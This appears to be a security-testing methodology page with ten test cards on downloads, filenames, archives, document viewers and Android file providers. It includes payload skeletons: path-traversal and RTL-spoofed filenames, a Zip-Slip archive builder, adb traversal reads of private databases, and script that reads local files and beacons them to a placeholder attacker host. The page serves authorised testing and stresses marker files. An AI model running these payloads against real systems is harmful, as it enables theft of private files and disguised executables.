---
description: >-
  10 test cards for download filenames and types, viewers, archives, document
  import, Android providers, pickers and desktop file marking.
---

# DLF · Downloads, Files and Documents

The boundary between **server-controlled content and the user's filesystem and viewers**: where a download lands, what it is called, which app opens it, and under which origin. Also the reverse path: file pickers, uploads, document types the app registers, and Android providers.

**Root cause pattern:** server-chosen names and types reach the filesystem unchecked; files open in an origin with more privilege than their source; pickers and providers expose paths the user never chose.

**Attacker models:** `W` page that serves a file · `C` content author (shared file) · `A` co-installed app. **Typical programs that pay:** browser programs (download warning/origin bypass: mid tier) and app programs (file overwrite in the app container, private file exposure through providers: high).

{% hint style="info" %}
**Start here.** DLF-01 (every name/type permutation, cheap to run unattended), DLF-04 (what origin a downloaded HTML/SVG opens under), DLF-07 (Android providers/choosers). Use **marker files** only; never overwrite anything you did not create.
{% endhint %}

| ID     | Case                                                                                                     | Attacker | Gesture | Oracle                   | Typical program fit |
| ------ | -------------------------------------------------------------------------------------------------------- | -------- | ------- | ------------------------ | ------------------- |
| DLF-01 | Filename handling: traversal, absolute paths, NUL, reserved names, bidi extension spoof, over-long names | W        | G0–G1   | native result            | browser / app       |
| DLF-02 | Type-versus-extension confusion; download rendered inline in an app or file origin                       | W        | G0      | execution-context beacon | browser / app       |
| DLF-03 | Download without prompt; `blob:`/`data:` downloads skipping warnings and reputation checks               | W        | G0      | native result            | browser             |
| DLF-04 | Opening downloaded HTML, SVG or PDF: script origin, reach to app container and other downloads           | W, C     | G1–G2   | cross-origin read        | browser / app       |
| DLF-05 | Archive handling: path traversal on extract, symlinks, extraction into shared containers                 | C        | G1      | native result            | app                 |
| DLF-06 | Document-type import and open-in-place overwriting app data                                              | A, C     | G1      | native result            | app                 |
| DLF-07 | Android content/file providers: exported paths; upload of app-private files via the chooser              | A, W     | G0–G1   | native result            | app                 |
| DLF-08 | Upload-picker behaviour: preselected paths, drag-and-drop, directory upload, camera capture              | W        | G1–G2   | cross-origin read        | browser / app       |
| DLF-09 | Download UI: origin shown in the prompt, target of the post-download "open" action                       | W        | G1      | UI-vs-origin pair        | browser             |
| DLF-10 | Desktop: origin-marking attributes stripped, dangerous-type list gaps                                    | W        | G1      | native result            | browser (desktop)   |

<details>

<summary><strong>DLF-01 — Filename handling: traversal, absolute paths, NUL, reserved names, bidi extension spoof, over-long names</strong></summary>

**Why it works:** the filename comes from `Content-Disposition`, the URL, or `<a download>` and is joined to a directory without canonicalisation; the _displayed_ name is rendered with bidi controls that flip the extension.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-22 / CWE-73 / CWE-451

**Steps**

1. Serve one download per name from `<attacker-host>` (header `Content-Disposition: attachment; filename="<name>"` and `filename*=UTF-8''<enc>` variants) and `<a download="<name>">`.
2. After each, list the downloads directory and the app container (lab device): where did the file land, what is its final name?
3. Check the **displayed** name in the prompt, the downloads list and the share sheet (SPF-14).

**Payload skeleton (names)**

```
../../Library/<marker>.txt        ..\..\<marker>.txt        /<abs>/<marker>.txt
CON.txt  NUL.txt  AUX.txt  (reserved, Windows)       <marker>.txt%00.exe
invoice‮txt.exe   (RTL override → shown as "invoiceexe.txt")
AAAA…(260+ chars).txt    .htaccess-style dotfiles    name with trailing dot/space
```

**Oracle:** native result — marker file located outside the intended folder, or the extension shown to the user differs from the real one.

**Controls:** a benign name lands in the downloads folder with that name.

**Kill rules:** the platform sandbox canonicalises the path; the file lands safely with a sanitised name; you needed to write to a location only you could pick.

**Impact:** arbitrary-location write inside the app sandbox (high if it hits config/DB/plugin directories); display-name spoof → executable disguised as document on desktop.

**Chains to:** DLF-04, DLF-06 · **Prior art:** CVE-2024-43111 (long-press on a download link executed JS in a mobile browser — class lesson: the download path is a navigation path).

</details>

<details>

<summary><strong>DLF-02 — Type-versus-extension confusion; download rendered inline in an app or file origin</strong></summary>

**Why it works:** the viewer is chosen by `Content-Type`, file extension, or sniffing — and each layer decides differently. HTML served as `text/plain` or an image that is really SVG/HTML can end up rendered inline under a privileged origin (app scheme, `file:`, the vendor's own host).

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-436 / CWE-79

**Steps**

1. Serve one file with each mismatch: `.html` as `application/octet-stream`; `.txt` as `text/html`; `.svg` as `image/png`; `.pdf` as `text/html`; polyglots (HTML+JPEG, GIF89a-script); `X-Content-Type-Options: nosniff` on/off.
2. Open through the vendor's viewers: quick-look preview, in-app document viewer, "open in", share-to-app.
3. Record the **origin** the viewer gives the document (beacon).

**Payload skeleton**

```
HTTP/1.1 200 OK
Content-Type: text/plain
Content-Disposition: inline; filename="x.txt"

<script>navigator.sendBeacon('https://<attacker-host>/log?case=DLF-02',location.origin)</script>
```

**Oracle:** execution-context beacon with an origin that is the app/file/vendor origin (not `<attacker-host>`).

**Controls:** the correctly typed file renders as designed; `nosniff` is respected.

**Kill rules:** script runs only in an opaque sandbox with no network/data; origin is `<attacker-host>` itself.

**Chains to:** DLF-04, NAV-08 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>DLF-03 — Download without prompt; blob: and data: downloads skipping warnings and reputation checks</strong></summary>

**Why it works:** reputation and "dangerous file" checks are keyed to the _source URL_ and _final extension_; `blob:`/`data:` downloads created by script have no useful source URL, and programmatic clicks start downloads without a gesture or prompt.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-693

**Steps**

1. Script-trigger downloads: `<a download>.click()`, `location = blob:`, `iframe.src = <attachment URL>`, a chain of redirects; with and without gesture.
2. Observe: prompt, silent save, file type warnings; repeat with executable/installer types (use a harmless marker with that extension; on mobile: profile/config files, `.ipa`/`.apk` handlers).
3. Compare with the same file from a normal `https` URL.

**Payload skeleton**

```js
const b = new Blob(['marker'], {type:'application/octet-stream'});
const a = Object.assign(document.createElement('a'), {href: URL.createObjectURL(b), download:'<marker>.<ext>'});
document.body.append(a); a.click();
```

**Oracle:** native result — file written without prompt/warning where a normal download prompts.

**Controls:** the same file from an https URL triggers the documented prompt.

**Kill rules:** the platform shows its own save sheet; type is harmless and warnings apply only to executable types the OS does not run.

**Impact:** silent file drop → chain with DLF-04/DLF-06 (opening, overwrite).

**Chains to:** DLF-04 · **Prior art:** CVE-2024-43111.

</details>

<details>

<summary><strong>DLF-04 — Opening downloaded HTML, SVG or PDF: script origin, reach to app container and other downloads</strong></summary>

**Why it works:** a downloaded HTML opens under `file://` or an app-asset origin; legacy settings let it read other local files (`allowFileAccessFromFileURLs` and friends) and other downloaded files — including a _second_ download you planted.

**Attacker / gesture:** `W`, `C` · `G1–G2` · **Class:** CWE-73 / CWE-200

**Steps**

1. Download two marker files: `a.html` (your script) and `secret.txt` containing a random value.
2. Open `a.html` through the app's viewer; `fetch('secret.txt')` / `fetch('file:///<path>')` / `iframe` the other file / read `localStorage` of the file origin; try to reach the app container paths you know on the lab device.
3. Repeat for SVG (script, `foreignObject`, external entity forms) and PDF (JavaScript actions, link actions to `file:`/internal schemes).

**Payload skeleton**

```html
<script>
fetch('./secret.txt').then(r=>r.text()).then(t=>navigator.sendBeacon('https://<attacker-host>/log?case=DLF-04',t));
fetch('file:///<app-container-marker>').then(r=>r.text()).then(t=>navigator.sendBeacon('https://<attacker-host>/log?case=DLF-04b',t.slice(0,60)));
</script>
```

**Oracle:** cross-origin read — marker content reaches the listener.

**Controls:** the same fetch from an https page fails; a bare reference WebView with default flags denies file→file reads.

**Differential baseline:** upstream browser opens downloaded HTML with a unique opaque origin.

**Kill rules:** document runs with an opaque origin; no network egress; no access to anything but itself.

**Impact:** read other local files/app data through a downloaded document → mid/high.

**Chains to:** ISO-06, NAV-08 · **Prior art:** OWASP MASTG file-access tests.

</details>

<details>

<summary><strong>DLF-05 — Archive handling: path traversal on extract, symlinks, extraction into shared containers</strong></summary>

**Why it works:** the app unpacks ZIP/TAR/theme/plugin/mini-app packages and joins entry names to the destination without checking `..`, absolute paths or symlinks (Zip-Slip class).

**Attacker / gesture:** `C` · `G1` · **Class:** CWE-22 / CWE-59

**Steps**

1. Find features that unpack archives: mini-app/package installers, theme/wallpaper import, backup restore, offline pages, extension import, document formats.
2. Build an archive with entries `../<marker>`, `/abs/<marker>`, a symlink pointing outside, and an entry that overwrites a _marker file you created_ in the target directory.
3. Trigger the import; look for the marker outside the destination.

**Payload skeleton**

```bash
python3 - <<'PY'
import zipfile
z = zipfile.ZipFile('<out>.zip','w'); z.writestr('../../<marker>.txt','x'); z.writestr('ok.txt','x'); z.close()
PY
```

**Oracle:** native result — marker file outside the extraction directory.

**Controls:** a well-formed archive extracts normally.

**Kill rules:** extraction library normalises paths; destination is a throwaway directory with nothing reachable.

**Chains to:** DLF-06, CFG-09 · **Prior art:** no public reference collected (Zip-Slip is a well-known class; cite the archive-handling guidance in OWASP when reporting).

</details>

<details>

<summary><strong>DLF-06 — Document-type import and open-in-place overwriting app data</strong></summary>

**Why it works:** the app registers document types (`CFBundleDocumentTypes`/intent filters) and "open in place"; an incoming file with a name matching an internal file can _replace_ it (settings, DB, bookmarks, config) during import or when opened in place from a shared location.

**Attacker / gesture:** `A`, `C` · `G1` · **Class:** CWE-73 / CWE-641

**Steps**

1. List registered types and the handler: copy-in vs open-in-place.
2. Send a file whose **name** equals a known internal file (`config.json`, `bookmarks.<ext>`, `Preferences`) via Files/AirDrop/another app; open in the target.
3. Compare the internal file before/after (lab device; use a marker value).

**Oracle:** native result — internal file content replaced by the attacker-supplied marker.

**Controls:** a differently named file is imported into the documents folder only.

**Kill rules:** the app renames on collision; import only reads and never writes under the original name.

**Chains to:** DLF-05, CFG-04 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>DLF-07 — Android content providers and file providers: exported paths; upload of app-private files through the chooser</strong></summary>

**Why it works:** a `FileProvider` with a broad `<paths>` (`root-path`, `files-path` of `.`) or exported provider serves the app's private files; the chooser / "pick file" intent accepts a URI the page or another app chose, so the app itself can _upload its own database_ (or read it into the page).

**Attacker / gesture:** `A`, `W` · `G0–G1` · **Class:** CWE-200 / CWE-926 / CWE-73

**Steps**

1. Manifest: providers (`exported`, `grantUriPermissions`, `<path-permission>`), `res/xml/*paths*.xml` entries.
2. From a test app: `adb shell content read --uri content://<authority>/<path>`; query with traversal (`..%2F`), `openFile` with `r`/`rw`.
3. Page-driven: an `<input type=file>` or a "choose file" feature that accepts an intent result — craft a result `content://` URI pointing at a private file (`file:///data/data/<pkg>/…`) and see if it is uploaded to `<attacker-host>`.

**Payload skeleton**

```
adb shell content query --uri content://<authority>/<path>
adb shell content read  --uri content://<authority>/..%2Fdatabases%2F<marker-db>
```

**Oracle:** native result — private file bytes returned/uploaded.

**Controls:** the intended shared path works; private paths are denied.

**Kill rules:** `exported=false` with no grants; paths restricted to a cache sub-folder; requires root.

**Impact:** private app data (tokens/databases) readable by another app or by a web page → high.

**Chains to:** EXT-11, LOC-03 · **Prior art:** no public reference collected (cite OWASP MASTG Android provider tests when reporting).

</details>

<details>

<summary><strong>DLF-08 — Upload-picker behaviour: preselected paths, drag-and-drop, directory upload, camera capture</strong></summary>

**Why it works:** web content can influence what the picker offers (`accept`, `capture`, `webkitdirectory`); native pickers in vendor shells can start in sensitive folders, remember last paths, or let drag-and-drop from another app pass files without a deliberate choice.

**Attacker / gesture:** `W` · `G1–G2` · **Class:** CWE-200 / CWE-1021

**Steps**

1. Test `<input type=file multiple webkitdirectory capture>` flows; check initial location, whether hidden/system folders are visible, and what the page learns (file names, sizes, paths via `webkitRelativePath`).
2. iPad/desktop drag-and-drop from another app: does the page receive the file without the picker?
3. Click-jack the picker (one decoy tap triggers the file chooser; a second selects the preselected item).

**Oracle:** cross-origin read — marker file from outside the picker's expected scope arrives at the listener.

**Controls:** upstream browser requires an explicit selection.

**Kill rules:** the user must select the file themselves (documented behaviour).

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>DLF-09 — Download UI: origin shown in the prompt, target of the post-download "open" action</strong></summary>

**Why it works:** the prompt shows a host that may be the pending/initiating origin (SPF-11); the "Open" button after download opens the file in a viewer with the _app's_ privileges, not the browser's.

**Attacker / gesture:** `W` · `G1` · **Class:** CWE-451

**Steps**

1. Trigger a download mid-navigation or from a sub-frame/redirect chain; read the host in the prompt and compare with the real source origin.
2. Tap "Open" for each viewer-supported type; check which app/viewer and which origin handles it (DLF-02/04).

**Oracle:** UI-vs-origin pair — prompt screenshot vs listener log of the real source.

**Controls:** direct download shows the real host.

**Kill rules:** prompt names the real source; no privileged viewer opens.

**Chains to:** SPF-11, DLF-04 · **Prior art:** CVE-2020-9987 (address-bar state-management spoof in a mobile browser, for the class).

</details>

<details>

<summary><strong>DLF-10 — Desktop: origin-marking attributes stripped, dangerous-type list gaps</strong></summary>

**Why it works:** desktop OSes mark downloads (Mark-of-the-Web / quarantine attribute) so the shell warns before opening; the browser may fail to set it for certain paths (blob:, archive members, saved pages) or exclude extension types from its "dangerous" list.

**Attacker / gesture:** `W` · `G1` · **Class:** CWE-693 / CWE-1021

**Steps**

1. Download marker files of many types by several paths (DLF-03); check the marking attribute (macOS: `xattr -l <file>`; Windows: `Get-Content <file> -Stream Zone.Identifier`).
2. Compare the list of "dangerous" extensions the browser warns about against the OS's executable/script types (shortcut, script, installer, configuration-profile types).

**Oracle:** native result — attribute absent / no warning for a type the OS treats as executable.

**Controls:** upstream browser sets the attribute for the same path.

**Kill rules:** types are benign on that OS; only local-attacker scenario.

**Prior art:** no public reference collected.

</details>

## Sweeps and chains

* **Sibling sweep:** every download path (link, script, blob, data, redirect, frame, share) × every name/type permutation × every viewer.
* **Chains:** DLF-01 → DLF-06 (name collision overwrites app config) · DLF-03 → DLF-04 (silent drop then open under file origin) · DLF-07 → AUTH (private token file exposed).
* **Regression lane:** keep the name/type matrix and re-run on each release; viewer additions are new cells.

## Kill rules for this module

* [ ] The file lands only in the intended sandbox folder with a sanitised name → no traversal.
* [ ] Script in a downloaded document runs in an opaque origin with no reach → no impact.
* [ ] User must manually move, rename or open a file outside the app's own flow → out of the attacker model.
* [ ] You touched or overwrote files you did not create → stop; use markers only.
* [ ] Requires root/jailbreak, ADB-granted permissions, or a modified build → lab artefact.

## References

CVE-2024-43111 · CVE-2020-9987 · OWASP MASTG file-access and Android provider tests.
